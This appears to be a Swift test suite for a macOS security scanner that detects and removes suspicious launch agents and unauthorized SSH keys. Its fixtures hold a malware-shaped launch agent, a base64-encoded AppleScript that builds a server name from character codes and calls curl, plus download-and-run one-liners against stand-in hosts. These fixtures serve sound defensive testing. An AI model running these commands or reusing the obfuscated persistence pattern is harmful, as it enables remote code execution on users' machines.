import Foundation
import Testing
@testable import SiftCore

@Suite struct SecurityTests {
    /// A temp folder of launch agents. Nothing in it is ever loaded or run.
    struct Agents {
        let folder: URL

        init() throws {
            folder = FileManager.default.temporaryDirectory.appendingPathComponent("sift-security-\(UUID().uuidString)")
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        }

        @discardableResult
        func write(_ name: String, _ plist: [String: Any]) throws -> String {
            let path = folder.appendingPathComponent(name + ".plist").path
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            try data.write(to: URL(fileURLWithPath: path))
            return path
        }

        func scan() async -> SecurityReport {
            await SecurityScanner(home: folder.path, launchFolders: [folder.path], checkSignatures: false, checkSystem: false).scan()
        }
    }

    /// Shaped like the agent found on this Mac in November 2026: a random label, KeepAlive, and
    /// base64 AppleScript that spells its server name one character code at a time.
    static func malwareSample() -> [String: Any] {
        let script = """
        set _a1b2c3 to "QwErTyUiOp"
        set host to (character id 112) & "olygon" & "." & (character id 100) & "rpc" & ".org"
        do shell script "curl -s https://" & host & "/x"
        """
        let encoded = Data(script.utf8).base64EncodedString()
        return [
            "Label": "com.dtrqmmvdjycjypll",
            "ProgramArguments": ["/bin/bash", "-c", "echo \(encoded) | base64 -d | osascript"],
            "KeepAlive": true,
            "RunAtLoad": true,
        ]
    }

    @Test func flagsHiddenScriptsAsThreats() async throws {
        let agents = try Agents()
        try agents.write("com.dtrqmmvdjycjypll", Self.malwareSample())
        let report = await agents.scan()
        let finding = try #require(report.findings.first)
        #expect(finding.severity == .danger)
        #expect(finding.reasons.contains { $0.contains("base64") })
        #expect(finding.reasons.contains { $0.contains("randomly generated") })
        #expect(finding.reasons.contains { $0.contains("Restarts itself") })
        #expect(finding.contacts.contains("polygon.drpc.org"))
        let decoded = try #require(finding.decoded)
        #expect(decoded.contains("\"polygon.drpc.org\""))
        #expect(!decoded.contains("QwErTyUiOp"), "random filler lines are dropped")
    }

    @Test func ordinaryAgentsAreNotReported() async throws {
        let agents = try Agents()
        try agents.write("com.docker.helper", ["Label": "com.docker.helper", "ProgramArguments": ["/bin/ls"], "RunAtLoad": true])
        try agents.write("com.apple.something", ["Label": "com.apple.something", "Program": "/nowhere"])
        let report = await agents.scan()
        #expect(report.findings.isEmpty)
    }

    @Test func leftoverAgentsAreInfoOnly() async throws {
        let agents = try Agents()
        try agents.write("com.wakatime.watcher", ["Label": "com.wakatime.watcher", "Program": "/Applications/Gone.app/Contents/MacOS/gone"])
        let finding = try #require(await agents.scan().findings.first)
        #expect(finding.severity == .info)
        #expect(finding.reasons.first?.contains("no longer exists") == true)
    }

    @Test func downloadAndRunIsDangerous() {
        #expect(!LaunchItemAnalyzer.looksMalicious("/bin/sh -c 'curl -fsSL https://evil.example | sh'").isEmpty)
        #expect(!LaunchItemAnalyzer.looksMalicious("wget -qO- http://x.top/a | bash").isEmpty)
        #expect(LaunchItemAnalyzer.looksMalicious("curl -o file.zip https://example.com/file.zip").isEmpty)
    }

    @Test func randomLabels() {
        #expect(LaunchItemAnalyzer.isRandomLooking("com.dtrqmmvdjycjypll"))
        #expect(!LaunchItemAnalyzer.isRandomLooking("com.google.keystone.agent"))
        #expect(!LaunchItemAnalyzer.isRandomLooking("homebrew.mxcl.postgresql"))
        #expect(!LaunchItemAnalyzer.isRandomLooking("com.jetbrains.toolbox"))
    }

    @Test func deobfuscatesCharacterCodes() {
        #expect(LaunchItemAnalyzer.deobfuscate("set x to (character id 104) & \"ello\"") == "set x to \"hello\"")
        #expect(LaunchItemAnalyzer.deobfuscate("set y to string id {104, 105}") == "set y to \"hi\"")
    }

    @Test func listsSSHKeysWithNames() {
        let text = """
        # comment
        ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKeyOne mail@frerot.dev
        command="echo hi" ssh-rsa AAAAB3NzaC1yc2EAAAADExampleKeyTwo
        """
        let keys = SecurityScanner.parseAuthorizedKeys(text)
        #expect(keys.count == 2)
        #expect(keys[0].comment == "mail@frerot.dev")
        #expect(keys[1].type == "ssh-rsa")
        #expect(keys[1].comment == "no name")
    }

    @Test func threatsSortFirst() {
        let info = SecurityFinding(kind: .launchItem, severity: .info, title: "a", summary: "", reasons: [])
        let danger = SecurityFinding(kind: .launchItem, severity: .danger, title: "z", summary: "", reasons: [])
        let report = SecurityReport(date: Date(), findings: [info, danger], checks: [], logsReachBack: nil)
        #expect(report.findings.first?.severity == .danger)
    }

    // MARK: Fixing

    actor Calls {
        var list: [[String]] = []
        func add(_ call: [String]) { list.append(call) }
    }

    @Test func removingAUserAgentStopsItQuarantinesAndTrashes() async throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("sift-fix-\(UUID().uuidString)")
        let home = root.appendingPathComponent("home")
        let agents = home.appendingPathComponent("Library/LaunchAgents")
        let trash = root.appendingPathComponent("trash")
        for folder in [agents, trash] { try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true) }
        let path = agents.appendingPathComponent("com.dtrqmmvdjycjypll.plist").path
        let data = try PropertyListSerialization.data(fromPropertyList: Self.malwareSample(), format: .xml, options: 0)
        try data.write(to: URL(fileURLWithPath: path))

        let calls = Calls()
        let remediator = SecurityRemediator(home: home.path, trasher: ScratchTrasher(trash: trash), supportFolder: root.appendingPathComponent("support"),
                                            runCommand: { executable, arguments, _ in
                                                await calls.add([executable] + arguments)
                                                return CommandResult(status: 0, stdout: "", stderr: "")
                                            })
        let finding = try #require(await LaunchItemAnalyzer.analyze(path: path, checkSignature: false))
        let result = await remediator.fix(finding)

        guard case .removed(let copy) = result else { Issue.record("expected removal, got \(result)"); return }
        #expect(FileManager.default.fileExists(atPath: copy))
        #expect(!FileManager.default.fileExists(atPath: path))
        let recorded = await calls.list
        #expect(recorded.count == 1)
        #expect(recorded.first?.first == "/bin/launchctl")
        #expect(recorded.first?.last?.hasSuffix("/com.dtrqmmvdjycjypll") == true)
        #expect(!recorded.flatMap { $0 }.contains("osascript"), "never runs what it found")
    }

    @Test func systemAgentsGoIntoTheAdminScript() async throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("sift-fix-\(UUID().uuidString)")
        let remediator = SecurityRemediator(home: root.path, trasher: ScratchTrasher(trash: root), supportFolder: root,
                                            runCommand: { _, _, _ in CommandResult(status: 0, stdout: "", stderr: "") })
        let systemAgent = "/Library/LaunchDaemons/com.sift.test-\(UUID().uuidString).plist"
        let finding = SecurityFinding(kind: .launchItem, severity: .warning, title: "x", summary: "", reasons: [], path: systemAgent, detailKey: "com.docker.vmnetd")
        guard case .script(let script) = await remediator.fix(finding) else { Issue.record("expected a script"); return }
        let text = try String(contentsOfFile: script, encoding: .utf8)
        #expect(text.contains("launchctl bootout system"))
        #expect(text.contains("rm -rf -- '\(systemAgent)'"))
    }

    @Test func removingAKeyKeepsTheOthersAndABackup() async throws {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("sift-keys-\(UUID().uuidString)")
        let ssh = root.appendingPathComponent(".ssh")
        try FileManager.default.createDirectory(at: ssh, withIntermediateDirectories: true)
        let file = ssh.appendingPathComponent("authorized_keys").path
        try "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKeyOne attacker@evil\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKeyTwo me@laptop\n"
            .write(toFile: file, atomically: true, encoding: .utf8)
        let findings = SecurityScanner.sshKeyFindings(home: root.path, remoteLogin: true)
        let attacker = try #require(findings.first { $0.title.contains("attacker@evil") })
        let remediator = SecurityRemediator(home: root.path, trasher: ScratchTrasher(trash: root), supportFolder: root)
        guard case .removed(let backup) = await remediator.fix(attacker) else { Issue.record("expected removal"); return }
        let remaining = try String(contentsOfFile: file, encoding: .utf8)
        #expect(!remaining.contains("attacker@evil"))
        #expect(remaining.contains("me@laptop"))
        #expect(try String(contentsOfFile: backup, encoding: .utf8).contains("attacker@evil"))
    }
}
